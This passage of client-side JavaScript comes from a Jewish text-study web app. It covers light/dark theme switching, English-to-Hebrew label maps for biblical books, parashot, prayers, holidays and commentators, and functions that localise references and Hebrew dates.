            // a style pass while the class is on makes the new colours the
            // starting values, so nothing eases across when it comes off.
            const html = document.documentElement;
            html.classList.add('theme-switching');
            const settle = () => {
                void getComputedStyle(document.body).color;
                setTimeout(() => html.classList.remove('theme-switching'), 1);
            };

            // data-theme drives tokens.css [data-theme="dark"] token overrides (FOUC-safe)
            document.documentElement.dataset.theme = darkMode ? 'dark' : 'light';
            document.documentElement.classList.toggle('theme-dark', darkMode);
            document.body.classList.toggle('theme-dark', darkMode);
            document.documentElement.style.colorScheme = darkMode ? 'dark' : 'light';
            document.body.style.colorScheme = darkMode ? 'dark' : 'light';
            settle();
            syncThemeColorMeta(normalizeThemePreference(appState?.prefs?.theme) === 'system' ? '' : resolvedTheme);
        }

        // The two theme-color <meta media="(prefers-color-scheme: …)"> tags in
        // <head> colour the phone's status bar and browser toolbar. They follow
        // the system scheme, so a reader who picked Light on a dark phone (or
        // Dark on a light one) got a toolbar in the other theme's colour. A
        // chosen theme turns its own tag on for every scheme; System puts the
        // media queries back. The head script does the same before first paint.
        function syncThemeColorMeta(forcedTheme) {
            document.querySelectorAll('meta[name="theme-color"]').forEach((meta) => {
                const media = meta.getAttribute('data-media') || meta.getAttribute('media');
                if (!media) return;
                meta.setAttribute('data-media', media);
                meta.setAttribute('media', forcedTheme ? (media.includes(forcedTheme) ? 'all' : 'not all') : media);
            });
        }

        // Light / Dark / System radiogroup in Settings: the checked segment, the
        // roving tabindex and the labels in the language on screen.
        function updateThemeToggleUi(lang = getCurrentLanguage()) {
            if (!themeSegmented) return;

            const pref = normalizeThemePreference(appState?.prefs?.theme);
            const say = (key) => window.ShelahI18n.translate(lang, key);
            const modeKeys = { light: 'shell.theme_mode_light', dark: 'shell.theme_mode_dark', system: 'shell.theme_mode_system' };
            themeSegmented.dataset.theme = pref;
            themeSegmented.setAttribute('aria-label', say('shell.theme_group_label'));
            themeSegmented.querySelectorAll('[data-theme-option]').forEach((opt) => {
                const value = opt.getAttribute('data-theme-option') || '';
                const checked = value === pref;
                opt.setAttribute('aria-checked', checked ? 'true' : 'false');
                opt.tabIndex = checked ? 0 : -1;
                opt.textContent = say(modeKeys[value]);
            });
        }

        function setThemePreference(themePreference, options = {}) {
            const persist = options.persist !== false;
            appState.prefs.theme = normalizeThemePreference(themePreference);
            const apply = () => {
                applyThemePreferenceClass();
                updateThemeToggleUi();
            };
            // A switch the visitor made crosses over; applying a saved or system theme does not.
            if (persist && typeof withThemeReveal === 'function') withThemeReveal(apply);
            else apply();
            if (persist) {
                savePrefs();
            }
        }

        const systemThemeMediaQuery = window.matchMedia ? window.matchMedia('(prefers-color-scheme: dark)') : null;
        if (systemThemeMediaQuery) {
            const handleSystemThemeChange = () => {
                if (normalizeThemePreference(appState?.prefs?.theme) === 'system') {
                    applyThemePreferenceClass();
                    updateThemeToggleUi();
                }
            };

            systemThemeMediaQuery.addEventListener?.('change', handleSystemThemeChange);
        }

        // The small type tag on a search suggestion or shelf row, in the
        // language on screen (locales/<code>/shell.json type_*).
        const UI_TYPE_KEYS = {
            text: 'shell.type_text', verse: 'shell.type_verse', prayer: 'shell.type_prayer',
            community: 'shell.type_community', ask: 'shell.type_ask', history: 'shell.type_history',
            siddur: 'shell.siddur',
        };

        function uiTypeLabel(type) {
            return UI_TYPE_KEYS[type] ? t(UI_TYPE_KEYS[type]) : String(type || '');
        }

        function uiTypeLabels() {
            return Object.fromEntries(Object.keys(UI_TYPE_KEYS).map((type) => [type, uiTypeLabel(type)]));
        }

        const CATEGORY_HE_MAP = {
            'Tanakh': 'תנ״ך',
            'Torah': 'תורה',
            'Prophets': 'נביאים',
            'Writings': 'כתובים',
            'Mishnah': 'משנה',
            'Talmud': 'תלמוד',
            'Talmud Bavli': 'תלמוד בבלי',
            'Halakhah': 'הלכה',
            'Liturgy': 'ליטורגיה',
            'Sefaria text': 'טקסט מספריא',
            'Sefaria liturgy': 'ליטורגיה מספריא',
            'Community customs': 'מנהגי קהילה',
            'Popular Torah alias': 'כינוי נפוץ מהתורה',
            'AI synthesis': 'סינתזת בינה מלאכותית',
            'Chasidut': 'חסידות',
            'Other Chasidut Works': 'כתבי חסידות נוספים',
        };

        const HOLIDAY_HE_MAP = {
            'Regular Day': 'יום חול',
            'Shabbat': 'שבת',
            'Pesach': 'פסח',
            'Passover': 'פסח',
            'Shavuot': 'שבועות',
            'Sukkot': 'סוכות',
            'Shemini Atzeret': 'שמיני עצרת',
            'Simchat Torah': 'שמחת תורה',
            'Rosh Hashanah': 'ראש השנה',
            'Yom Kippur': 'יום כיפור',
            'Purim': 'פורים',
            'Chanukah': 'חנוכה',
            'Hanukkah': 'חנוכה',
            'Tu BiShvat': 'ט״ו בשבט',
            'Lag BaOmer': 'ל״ג בעומר',
            'Tisha BAv': 'תשעה באב',
            'Yom HaAtzmaut': 'יום העצמאות',
            'Yom HaShoah': 'יום השואה',
            'Yom Yerushalayim': 'יום ירושלים',
            'Parashat HaShavua': 'פרשת השבוע',
        };

        const PARASHA_HE_MAP = {
            'Bereshit': 'בראשית', 'Noach': 'נח', 'Lech-Lecha': 'לך לך', 'Vayera': 'וירא',
            'Chayei Sara': 'חיי שרה', 'Toldot': 'תולדות', 'Vayetze': 'ויצא', 'Vayishlach': 'וישלח',
            'Vayeshev': 'וישב', 'Miketz': 'מקץ', 'Vayigash': 'ויגש', 'Vayechi': 'ויחי',
            'Shemot': 'שמות', 'Vaera': 'וארא', 'Bo': 'בא', 'Beshalach': 'בשלח',
            'Yitro': 'יתרו', 'Mishpatim': 'משפטים', 'Terumah': 'תרומה', 'Tetzaveh': 'תצוה',
            'Ki Tisa': 'כי תשא', 'Vayakhel': 'ויקהל', 'Pekudei': 'פקודי',
            'Vayikra': 'ויקרא', 'Tzav': 'צו', 'Shemini': 'שמיני', 'Tazria': 'תזריע',
            'Metzora': 'מצורע', 'Achrei Mot': 'אחרי מות', 'Kedoshim': 'קדושים', 'Emor': 'אמור',
            'Behar': 'בהר', 'Bechukotai': 'בחוקותי', 'Bamidbar': 'במדבר', 'Naso': 'נשא',
            'Behaalotecha': 'בהעלותך', 'Shelach': 'שלח', 'Korach': 'קרח', 'Chukat': 'חקת',
            'Balak': 'בלק', 'Pinchas': 'פינחס', 'Matot': 'מטות', 'Masei': 'מסעי',
            'Devarim': 'דברים', 'Vaetchanan': 'ואתחנן', 'Eikev': 'עקב', 'Reeh': 'ראה',
            'Shoftim': 'שופטים', 'Ki Teitzei': 'כי תצא', 'Ki Tavo': 'כי תבוא', 'Nitzavim': 'נצבים',
            'Vayelech': 'וילך', 'Haazinu': 'האזינו', 'Vezot Haberakhah': 'וזאת הברכה',
            // Aliases for Hebcal's transliteration of the same parashot (calendar events).
            'Vayeilech': 'וילך', 'Behaalotcha': 'בהעלותך', 'Shlach': 'שלח',
            'Vayetzei': 'ויצא', 'Nasso': 'נשא', 'Shmini': 'שמיני',
        };

        const STATIC_HEBREW_TEXT_MAP = {
            'Save Current': 'שמור נוכחי',
            'Hide Sidebars': 'הסתר סרגלים',
            'Show Sidebars': 'הצג סרגלים',
            'Sign In': 'התחבר',
            'Sign Out': 'התנתק',
            'Terms of Service': 'תנאי השירות',
            'Privacy Policy': 'מדיניות הפרטיות',
            'Torah (5 Books)': 'תורה (חמשה חומשי תורה)',
            'Parashat HaShavua': 'פרשת השבוע',
            'Genesis (Bereishit)': 'בראשית',
            'Exodus (Shemot)': 'שמות',
            'Leviticus (Vayikra)': 'ויקרא',
            'Numbers (Bamidbar)': 'במדבר',
            'Deuteronomy (Devarim)': 'דברים',
            "Prophets (Nevi'im)": 'נביאים',
            'Writings': 'כתובים',
            'Joshua (Yehoshua)': 'יהושע',
            'Judges (Shoftim)': 'שופטים',
            'I Samuel (Shmuel I)': 'שמואל א׳',
            'II Samuel (Shmuel II)': 'שמואל ב׳',
            'I Kings (Melakhim I)': 'מלכים א׳',
            'II Kings (Melakhim II)': 'מלכים ב׳',
            'Isaiah (Yeshayahu)': 'ישעיהו',
            'Jeremiah (Yirmiyahu)': 'ירמיהו',
            'Ezekiel (Yechezkel)': 'יחזקאל',
            'Trei Asar (The Twelve)': 'תרי עשר',
            'Hoshea (Hosha)': 'הושע',
            'Yoel': 'יואל',
            'Ovadiah (Obadiah)': 'עובדיה',
            'Yonah (Jonah)': 'יונה',
            'Nachum (Nahum)': 'נחום',
            'Habakkuk (Chavakuk)': 'חבקוק',
            'Tzefaniah (Zephaniah)': 'צפניה',
            'Chaggai (Haggai)': 'חגי',
            'Zechariah (Zechariah)': 'זכריה',
            'Malachi (Malakhi)': 'מלאכי',
            'Hosea': 'הושע',
            'Joel': 'יואל',
            'Amos': 'עמוס',
            'Obadiah': 'עובדיה',
            'Jonah': 'יונה',
            'Micah': 'מיכה',
            'Nahum': 'נחום',
            'Habakkuk': 'חבקוק',
            'Zephaniah': 'צפניה',
            'Haggai': 'חגי',
            'Zechariah': 'זכריה',
            'Malachi': 'מלאכי',
            'Psalms (Tehillim)': 'תהילים',
            'Proverbs (Mishlei)': 'משלי',
            'Job (Iyov)': 'איוב',
            'Song of Songs (Shir HaShirim)': 'שיר השירים',
            'Ruth': 'רות',
            'Lamentations (Eicha)': 'איכה',
            'Ecclesiastes (Kohelet)': 'קהלת',
            'Esther (Megillat Esther)': 'אסתר',
            'Daniel (Daniyel)': 'דניאל',
            'Ezra': 'עזרא',
            'Nehemiah': 'נחמיה',
            'I Chronicles': 'דברי הימים א׳',
            'II Chronicles': 'דברי הימים ב׳',
            'Berakhot (Blessings)': 'ברכות',
            'Shabbat': 'שבת',
            'Pesachim (Passover)': 'פסחים',
            'Sukkah': 'סוכה',
            'Yom Tov': 'יום טוב',
            'Rosh Hashanah': 'ראש השנה',
            'Taanit (Fasting)': 'תענית',
            'Pirkei Avot (Ethics)': 'פרקי אבות',
            'Niddah (Family Purity)': 'נדה',
            'Berakhot': 'ברכות',
            'Pesachim': 'פסחים',
            'Sanhedrin': 'סנהדרין',
            'Kiddushin': 'קידושין',
            'Gittin': 'גיטין',
            'Niddah': 'נדה',
            'Shulchan Arukh OC': 'שולחן ערוך או״ח',
            'Shulchan Arukh YD': 'שולחן ערוך יו״ד',
            'Shulchan Arukh EH': 'שולחן ערוך אה״ע',
            'Shulchan Arukh CM': 'שולחן ערוך חו״מ',
            'Mishneh Torah': 'משנה תורה',
            'Kitzur Shulchan Arukh': 'קיצור שולחן ערוך',
            'Mishnah Berurah': 'משנה ברורה',
            'Torah Commentaries': 'מפרשי התורה',
            'Writings (Ketuvim)': 'כתובים',
            'Rashi on Torah': 'רש"י על התורה',
            'Ibn Ezra on Torah': 'אבן עזרא על התורה',
            'Ramban on Torah': 'רמב"ן על התורה',
            'Sforno on Torah': 'ספורנו על התורה',
            'Kli Yakar on Torah': 'כלי יקר על התורה',
            'Seder Zeraim': 'סדר זרעים',
            'Seder Moed': 'סדר מועד',
            'Seder Nashim': 'סדר נשים',
            'Seder Nezikin': 'סדר נזיקין',
            'Seder Kodashim': 'סדר קדשים',
            'Seder Tahorot': 'סדר טהרות',
            'Layout': 'פריסה',
            'Text Size': 'גודל טקסט',
            'Density': 'ריווח',
            'Bilingual': 'דו-לשוני',
            'English': 'אנגלית',
            'Hebrew': 'עברית',
            'Highlight a passage to load linked commentaries. Highlight one word to see its meaning.': 'סמן קטע כדי לטעון מפרשים מקושרים. סמן מילה אחת כדי לראות את פירושה.',
            'Answer': 'תשובה',
            'Trust & Method': 'אמינות ושיטה',
            'Fallback Summary': 'סיכום חלופי',
            'Primary Sources': 'מקורות ראשוניים',
            'Community Traditions': 'מסורות קהילתיות',
            'Encyclopedia Context': 'הקשר אנציקלופדי',
            'Source Name': 'שם המקור',
            'Laws of blessings and prayer': 'הלכות ברכות ותפילה',
            'Laws of berakhot and prayer': 'הלכות ברכות ותפילה',
            'Abridged code of Jewish law': 'קיצור ההלכה היהודית',
            'Laws of Torah study': 'הלכות תלמוד תורה',
            'Morning conduct': 'הנהגת הבוקר',
            'First page of Talmud Bavli': 'הדף הראשון בתלמוד הבבלי',
            'Ethics of the Fathers': 'מסכת אבות',
            'Laws of Pesach': 'הלכות פסח',
            'Laws of Shabbat': 'הלכות שבת',
            'The journey out of Egypt': 'יציאת מצרים',
            'The beginning of creation': 'תחילת הבריאה',
            'Proverbs of Solomon': 'משלי שלמה',
            'Psalms of David': 'תהילים לדוד',
            'Browse Jewish Library': 'עיון בספרייה היהודית',
            'Text Library (Browse Categories)': 'ספריית טקסטים',
            'All Topics & Texts': 'כל הנושאים והטקסטים',
            'Ashkenaz Community Customs': 'מנהגי קהילת אשכנז',
            'Siddur Sefard': 'סידור ספרד',
            'Mishneh Torah, Forbidden Foods': 'משנה תורה, הלכות מאכלות אסורות',
        };

        const PRAYER_HE_MAP = {
            'Upon Arising': 'ברכות השחר',
            'Weekday Shacharit': 'שחרית (ימי חול)',
            'Weekday Mincha': 'מנחה (ימי חול)',
            'Weekday Maariv': 'מעריב (ימי חול)',
            'Shabbat Shacharit': 'שחרית של שבת',
            'Shabbat Mincha': 'מנחה של שבת',
            'Kiddush': 'קידוש',
            'Havdalah': 'הבדלה',
            'Bedtime Shema': 'קריאת שמע שעל המיטה',
            'Kiddush Levanah': 'קידוש לבנה',
            'Holiday Prayers': 'תפילות חגים',
            'Shacharit (Morning)': 'שחרית',
            'Mincha (Afternoon)': 'מנחה',
            'Maariv (Evening)': 'מעריב',
            'Shabbat Prayers': 'תפילות שבת',
            'Kiddush & Havdalah': 'קידוש והבדלה',
            'Morning Blessings': 'ברכות הבוקר',
        };

        // Keys are every spelling the app meets: the community picker's option
        // values and the `name` of each customs/*.json file (the AI answer's
        // customs list carries the latter, e.g. 'Ashkenazi', 'Bukharan').
        const COMMUNITY_HE_MAP = {
            'Ashkenaz': 'אשכנז',
            'Ashkenazi': 'אשכנז',
            'Sefardic': 'ספרדי',
            'Sephardi': 'ספרדי',
            'Iraqi': 'עיראקי',
            'Syrian': 'סורי',
            'Yemenite': 'תימני',
            'Moroccan': 'מרוקאי',
            'Kavkazi': 'קווקזי',
            'Mountain (Kavkazi)': 'קווקזי',
            'Israeli': 'ישראלי',
            'Bukharian': 'בוכרי',
            'Bukharan': 'בוכרי',
            'Persian': 'פרסי',
            'Ethiopian': 'אתיופי',
            'Georgian': 'גרוזיני',
            'Greek-Romaniote': 'רומניוטי',
            'Greek / Romaniote': 'רומניוטי',
            'turkish-ottoman-sefardic': 'טורקי-עות׳מאני',
            'Turkish-Ottoman Sefardic': 'טורקי-עות׳מאני',
            'Turkish-Ottoman': 'טורקי-עות׳מאני',
        };

        const COMMENTARY_AUTHOR_HE_MAP = {
            'Rashi': 'רש"י',
            'Ibn Ezra': 'אבן עזרא',
            'Ramban': 'רמב"ן',
            'Sforno': 'ספורנו',
            'Kli Yakar': 'כלי יקר',
            'Rashbam': 'רשב"ם',
            'Shadal': 'שד"ל',
            'Metsudat David': 'מצודת דוד',
            'Metsudat Zion': 'מצודת ציון',
            'Malbim': 'מלבי"ם',
            'Abarbanel': 'אברבנאל',
            'Haamek Davar': 'העמק דבר',
            'HaKtav VeHaKabbalah': 'הכתב והקבלה',
            'HaKtav VeHakabalah': 'הכתב והקבלה',
            'Mizrachi': 'מזרחי',
            'Or HaChaim': 'אור החיים',
            'Or HaChayim': 'אור החיים',
            'Rabbeinu Bahya': 'רבנו בחיי',
            'Rabbeinu Bachya': 'רבנו בחיי',
            'Daat Zekenim': 'דעת זקנים',
            'Daat Zekenim MiBaalei HaTosafot': 'דעת זקנים מבעלי התוספות',
            'Bekhor Shor': 'בכור שור',
            'Chizkuni': 'חזקוני',
            'Gur Aryeh': 'גור אריה',
            'Siftei Chakhamim': 'שפתי חכמים',
            'Ralbag': 'רלב"ג',
            'Radak': 'רד"ק',
            'Rashi on Torah': 'רש"י על התורה',
            'Tosafot': 'תוספות',
            'Bartenura': 'ברטנורא',
            'Bertinoro': 'ברטנורא',
            'Maharsha': 'מהרש"א',
        };

        const TALMUD_SECTION_HE_MAP = {
            'MEEIMATAI': 'מאימתי',
            'HAYAH KOREI': 'היה קורא',
            'MI SHEMETU': 'מי שמתו',
            'TEFILLAT HASHACHAR': 'תפילת השחר',
        };

        // The language on screen when it is neither English nor Hebrew. English
        // shows data as it arrives; Hebrew has the maps above. Every other
        // language takes its names from locales/<code>/names.json, which
        // static/js/i18n.js fetches when the language is shown.
        function otherLanguage() {
            const lang = getCurrentLanguage();
            return lang === 'en' || lang === 'he' ? null : lang;
        }

        // `text`'s own spelling in the language on screen, or null.
        function ownName(text, lang = otherLanguage()) {
            return lang ? window.ShelahI18n.name(lang, text) : null;
        }

        function ownNameOr(text) {
            const raw = String(text || '').replace(/\s+/g, ' ').trim();
            return ownName(raw) || raw;
        }

        // A counted name template ("{count} candles"), filled, or null.
        function ownTemplate(key, count) {
            const tpl = ownName(key);
            return tpl ? tpl.replaceAll('{count}', String(count)) : null;
        }

        // A work's own spelling: the name itself, or the pieces of a
        // "Mishnah Ketubot" / "Mishneh Torah, Torah Study" style title.
        function ownBookName(book, lang = otherLanguage()) {
            const direct = ownName(book, lang) || ownName(normalizeChapterGridBookName(book), lang);
            if (direct) return direct;
            const comma = book.indexOf(', ');
            if (comma > 0) {
                const head = ownName(book.slice(0, comma), lang);
                const tail = ownBookName(book.slice(comma + 2), lang);
                return head && tail ? `${head}, ${tail}` : null;
            }
            const space = book.indexOf(' ');
            if (space > 0 && /^(Mishnah|Tosefta)$/.test(book.slice(0, space))) {
                const head = ownName(book.slice(0, space), lang);
                const tail = ownBookName(book.slice(space + 1), lang);
                return head && tail ? `${head} ${tail}` : null;
            }
            return ownCommentaryTitle(book, lang);
        }

        // "Genesis 1:3" -> "Genèse 1:3": the book part of a reference in
        // the language on screen; the numbers stay as they are.
        function localizeReferenceOther(raw) {
            const direct = ownName(raw);
            if (direct) return direct;
            for (const pattern of [TALMUD_REF_RE, CHAPTER_RANGE_REF_RE, CHAPTER_VERSE_REF_RE, TRAILING_SECTION_RE]) {
                const match = pattern.exec(raw);
                if (!match) continue;
                const book = match[1];
                const own = ownBookName(book);
                if (own) return `${own}${raw.slice(book.length)}`;
            }
            return ownBookName(raw) || raw;
        }

        function getHebrewStaticLabel(text) {
            const key = String(text || '').replace(/\s+/g, ' ').trim();
            if (!key) return null;
            return STATIC_HEBREW_TEXT_MAP[key] || null;
        }

        function translateStaticLabel(text) {
            const key = String(text || '').replace(/\s+/g, ' ').trim();
            if (!key) return key;
            if (!isHebrewMode()) return ownNameOr(key);
            return getHebrewStaticLabel(key) || ownBookName(key, 'he') || key;
        }

        const PRAYER_TITLE_HE_KEYWORDS = [
            [/edot\s*ha\s*mizrach/gi, 'עדות המזרח'],
            [/ashkenaz(?:ic|i)?/gi, 'אשכנז'],
            [/sephard(?:ic|i)?/gi, 'ספרד'],
            [/sefard(?:ic|i)?/gi, 'ספרד'],
            [/weekday/gi, 'ימי חול'],
            [/shabbat/gi, 'שבת'],
            [/holidays?/gi, 'חגים'],
            [/holiday/gi, 'חג'],
            [/siddur/gi, 'סידור'],
            [/machzor/gi, 'מחזור'],
            [/haggadah/gi, 'הגדה'],
            [/linear/gi, 'ליניארי'],
            [/shacharit/gi, 'שחרית'],
            [/mincha/gi, 'מנחה'],
            [/maariv|arvit/gi, 'מעריב'],
            [/kiddush/gi, 'קידוש'],
            [/havdalah/gi, 'הבדלה'],
            [/selichot/gi, 'סליחות'],
            [/hallel/gi, 'הלל'],
            [/yizkor/gi, 'יזכור'],
            [/akdamut\s*milin/gi, 'אקדמות מילין'],
            [/hadran/gi, 'הדרן'],
            [/for\s*tanakh/gi, 'לתנ״ך'],
            [/kabbalat/gi, 'קבלת'],
            [/keter\s*malkhut/gi, 'כתר מלכות'],
            [/ketubah/gi, 'כתובה'],
            [/\btexts?\b/gi, 'טקסטים'],
            [/lekha\s*dodi/gi, 'לכה דודי'],
            [/perek\s*shirah/gi, 'פרק שירה'],
            [/shalom\s*aleichem/gi, 'שלום עליכם'],
            [/shir\s*ha\s*kavod/gi, 'שיר הכבוד'],
            [/tikkun\s*ha\s*klali/gi, 'תיקון הכללי'],
            [/unetaneh\s*tokef/gi, 'ונתנה תוקף'],
            [/yedid\s*nefesh/gi, 'ידיד נפש'],
            [/pesach|passover/gi, 'פסח'],
            [/rosh\s*hashanah/gi, 'ראש השנה'],
            [/yom\s*kippur/gi, 'יום כיפור'],
            [/sukkot/gi, 'סוכות'],
            [/shavuot/gi, 'שבועות'],
        ];

        function getHebrewBookDisplayName(bookName) {
            const raw = String(bookName || '').trim();
            if (!raw) return raw;

            const normalized = normalizeChapterGridBookName(raw);
            return getHebrewStaticLabel(withHebrewBookName(normalized))
                || getHebrewStaticLabel(normalized)
                || getHebrewStaticLabel(raw)
                || ownBookName(normalized, 'he')
                || normalized;
        }

        // Gematria for Hebrew-mode labels ("5" -> "ה׳"); digits pass through
        // if static/js/hebrew-ref.js somehow didn't load.
        function hebrewNumber(value) {
            return hebrewRef ? hebrewRef.hebrewNumeral(Number(value)) : String(value);
        }

        function localizeReferenceLabel(value) {
            const raw = String(value || '').replace(/\s+/g, ' ').trim();
            if (!raw) return raw;
            if (!isHebrewMode()) return otherLanguage() ? localizeReferenceOther(raw) : raw;

            const direct = getHebrewStaticLabel(raw);
            if (direct) return direct;

            const talmudMatch = TALMUD_REF_RE.exec(raw);
            if (talmudMatch) {
                const book = getHebrewBookDisplayName(talmudMatch[1]);
                const dafLine = talmudMatch[4] ? `:${talmudMatch[4]}` : '';
                const dafToken = localizeDafToken(`${talmudMatch[2]}${talmudMatch[3]}${dafLine}`);
                return `${book} ${dafToken}`;
            }

            const chapterRangeMatch = CHAPTER_RANGE_REF_RE.exec(raw);
            if (chapterRangeMatch) {
                const book = getHebrewBookDisplayName(chapterRangeMatch[1]);
                const startChapter = hebrewNumber(chapterRangeMatch[2]);
                const startVerse = hebrewNumber(chapterRangeMatch[3]);
                const endChapter = hebrewNumber(chapterRangeMatch[4]);
                const endVerse = hebrewNumber(chapterRangeMatch[5]);
                return `${book} ${startChapter}:${startVerse}-${endChapter}:${endVerse}`;
            }

            const chapterMatch = CHAPTER_VERSE_REF_RE.exec(raw);
            if (chapterMatch) {
                const book = getHebrewBookDisplayName(chapterMatch[1]);
                const chapter = hebrewNumber(chapterMatch[2]);
                const verse = chapterMatch[3] ? `:${hebrewNumber(chapterMatch[3])}` : '';
                return `${book} ${chapter}${verse}`;
            }

            const plainBook = getHebrewBookDisplayName(raw);
            if (plainBook && plainBook !== raw) {
                return plainBook;
            }

            return raw;
        }

        function getPrayerDisplayName(name) {
            const raw = String(name || '').trim();
            if (!raw) return raw;
            if (!isHebrewMode()) return ownNameOr(raw);

            const direct = PRAYER_HE_MAP[raw] || getHebrewStaticLabel(raw);
            if (direct) return direct;

            let localized = raw;
            /** @type {Array<[RegExp, string]>} */ (PRAYER_TITLE_HE_KEYWORDS).forEach(([pattern, replacement]) => {
                localized = localized.replace(pattern, replacement);
            });
            return localized.replace(/\s{2,}/g, ' ').trim();
        }

        function localizeLooseHebrewPhrase(text) {
            const raw = String(text || '').replace(/\s+/g, ' ').trim();
            if (!raw) return raw;
            if (!isHebrewMode()) return ownNameOr(raw);

            const direct = getHebrewStaticLabel(raw);
            if (direct) return direct;

            let localized = raw;
            /** @type {Array<[RegExp, string]>} */ (PRAYER_TITLE_HE_KEYWORDS).forEach(([pattern, replacement]) => {
                localized = localized.replace(pattern, replacement);
            });

            localized = localized
                .replace(/\bLaws of\b/gi, 'הלכות')
                .replace(/\bin depth\b/gi, 'בעיון')
                .replace(/Whoever\s+saves\s+one\s+life(?:\.\.\.)?/gi, 'כל המקיים נפש אחת...')
                .replace(/First\s+page\s+of\s+Talmud\s+Bavli/gi, 'הדף הראשון בתלמוד הבבלי');

            return localized.replace(/\s{2,}/g, ' ').trim();
        }

        function getCommunityDisplayName(name) {
            const raw = String(name || '').trim();
            if (!raw) return raw;
            if (!isHebrewMode()) return ownNameOr(raw);
            return COMMUNITY_HE_MAP[raw] || raw;
        }

        // "Bartenura on Torah" in the language on screen, from the pieces when
        // the whole title has no entry of its own; null when a piece is
        // missing (a half-translated title mixes scripts, so it stays whole).
        function ownCommentaryTitle(raw, lang = otherLanguage()) {
            const direct = ownName(raw, lang);
            if (direct) return direct;
            const on = /^(.+?)\s+on\s+(?:the\s+)?(\S.*)$/i.exec(raw);
            const tpl = on && ownName('tpl_commentary_on', lang);
            if (!tpl) return null;
            const author = ownName(on[1], lang);
            const target = ownName(on[2], lang) || ownBookName(on[2], lang);
            return author && target ? tpl.replace('{author}', author).replace('{target}', target) : null;
        }

        function getCommentaryAuthorDisplayName(name) {
            const raw = String(name || '').replace(/\s+/g, ' ').trim();
            if (!raw) return raw;
            if (!isHebrewMode()) return otherLanguage() ? (ownCommentaryTitle(raw) || raw) : raw;

            const normalized = raw
                .replaceAll(/[’']/g, "'")
                .replace(/\s+/g, ' ')
                .trim();

            return COMMENTARY_AUTHOR_HE_MAP[raw]
                || COMMENTARY_AUTHOR_HE_MAP[normalized]
                || getHebrewStaticLabel(raw)
                || getHebrewStaticLabel(normalized)
                || localizeLooseHebrewPhrase(raw)
                || raw;
        }

        function localizeDafToken(token) {
            const raw = String(token || '').trim();
            const match = /^(\d+)([ab])(?::(\d+))?$/i.exec(raw);
            if (!match) return raw;
            const side = match[2].toLowerCase() === 'a' ? 'ע״א' : 'ע״ב';
            const line = match[3] ? `:${hebrewNumber(match[3])}` : '';
            return `${hebrewNumber(match[1])} ${side}${line}`;
        }

        function localizeTalmudSectionLabel(label) {
            const raw = String(label || '').replace(/\s+/g, ' ').trim();
            if (!raw || !isHebrewMode()) return raw;
            const canonical = raw.toUpperCase();
            return TALMUD_SECTION_HE_MAP[canonical]
                || localizeLooseHebrewPhrase(raw)
                || raw;
        }

        // ref -> { heRef, en, he } from the links payload: Sefaria's own
        // Hebrew ref and the commentator's short title in both languages.
        const commentaryRefMeta = new Map();

        function localizeCommentaryReferenceLabel(ref) {
            const raw = String(ref || '').replace(/\s+/g, ' ').trim();
            if (!raw) return raw;
            if (!isHebrewMode()) {
                if (!otherLanguage()) return raw;
                const onMatch = COMMENTARY_ON_RE.exec(raw);
                const tpl = onMatch && ownName('tpl_commentary_on');
                if (tpl) {
                    return tpl
                        .replace('{author}', getCommentaryAuthorDisplayName(onMatch[1]))
                        .replace('{target}', localizeReferenceOther(onMatch[2]));
                }
                return localizeReferenceOther(raw);
            }
            const sefariaHeRef = commentaryRefMeta.get(raw)?.heRef;
            if (sefariaHeRef) return sefariaHeRef;

            const onMatch = COMMENTARY_ON_RE.exec(raw);
            if (onMatch) {
                const author = getCommentaryAuthorDisplayName(onMatch[1]);
                const target = localizeReferenceLabel(onMatch[2]);
                return `${author} על ${target}`;
            }

            return localizeReferenceLabel(raw)
                || localizeLooseHebrewPhrase(raw)
                || raw;
        }

        function normalizeHebrewDateDisplay(rawDate) {
            const raw = String(rawDate || '').replace(/\s+/g, ' ').trim();
            if (!raw) return raw;
            if (!isHebrewMode()) return raw;

            if (containsHebrewLetters(raw)) {
                return raw;
            }

            const monthMap = window.ShelahHebrewRef?.HEBREW_MONTHS || {};

            // Longest first, so "Adar II" isn't read as "Adar" + "II".
            let localized = raw;
            Object.entries(monthMap)
                .sort(([a], [b]) => b.length - a.length)
                .forEach(([monthEn, monthHe]) => {
                    localized = localized.replace(new RegExp(String.raw`\b${monthEn}\b`, 'gi'), monthHe);
                });

            // "15 Tishrei 5787" (or "Tishrei 5787 15") -> "ט״ו בתשרי תשפ״ז".
            const numeral = window.ShelahHebrewRef?.hebrewNumeral || String;
            const dmy = /^(\d{1,2})\s+([^\d\s]+(?:\s+[^\d\s]+)*)\s+(\d{4})$/.exec(localized);
            const mdy = /^([^\d\s]+(?:\s+[^\d\s]+)*)\s+(\d{4})\s+(\d{1,2})$/.exec(localized);
            if (dmy || mdy) {
                const [day, month, year] = dmy ? [dmy[1], dmy[2], dmy[3]] : [mdy[3], mdy[1], mdy[2]];
                return `${numeral(Number(day))} ב${month.trim()} ${numeral(Number(year))}`;
            }

            return localized;
        }

        // The header's Hebrew date is the zmanim location's: /api/zmanim
        // works it out in that place's timezone and rolls it over at its
        // sunset. /api/daily-study's server-side date only fills in until
        // the zmanim answer arrives.
        let hebrewDateFromLocation = false;
        function setLocationHebrewDate(hebrewDate) {
            const dateEl = document.getElementById('hebrewDateDisplay');
            const value = String(hebrewDate || '').trim();
            if (!dateEl || !value) return;
            hebrewDateFromLocation = true;
            if (dateEl.dataset.en === value) return;
            dateEl.dataset.en = value;
            delete dateEl.dataset.he;
            refreshHebrewDateDisplay();
            syncHebrewDateMobilePosition();
        }

        function refreshHebrewDateDisplay(lang = getCurrentLanguage()) {
            const dateEl = document.getElementById('hebrewDateDisplay');
            if (!dateEl) return;

            if (!dateEl.dataset.en) {
                dateEl.dataset.en = String(dateEl.textContent || '').trim();
            }

            if (lang === 'he') {
                dateEl.dataset.he = normalizeHebrewDateDisplay(dateEl.dataset.en);
                dateEl.textContent = dateEl.dataset.he || dateEl.dataset.en;
                dateEl.setAttribute('dir', 'rtl');
                return;
            }

            dateEl.textContent = otherLanguage() ? localizeHebrewMonths(dateEl.dataset.en) : dateEl.dataset.en;
            dateEl.setAttribute('dir', 'auto');
        }

        // "24 Kislev 5787" -> "24 кислева 5787": each English month name the
        // header can carry, in the language on screen.
        function localizeHebrewMonths(text) {
            const monthMap = window.ShelahHebrewRef?.HEBREW_MONTHS || {};
            let localized = String(text || '');
            [...Object.keys(monthMap), ...Object.keys(HEBREW_MONTH_ALIASES)]
                .sort((a, b) => b.length - a.length)
                .forEach((monthEn) => {
                    const own = ownMonthName(monthEn);
                    if (own) localized = localized.replace(new RegExp(String.raw`\b${monthEn}\b`, 'g'), own);
                });
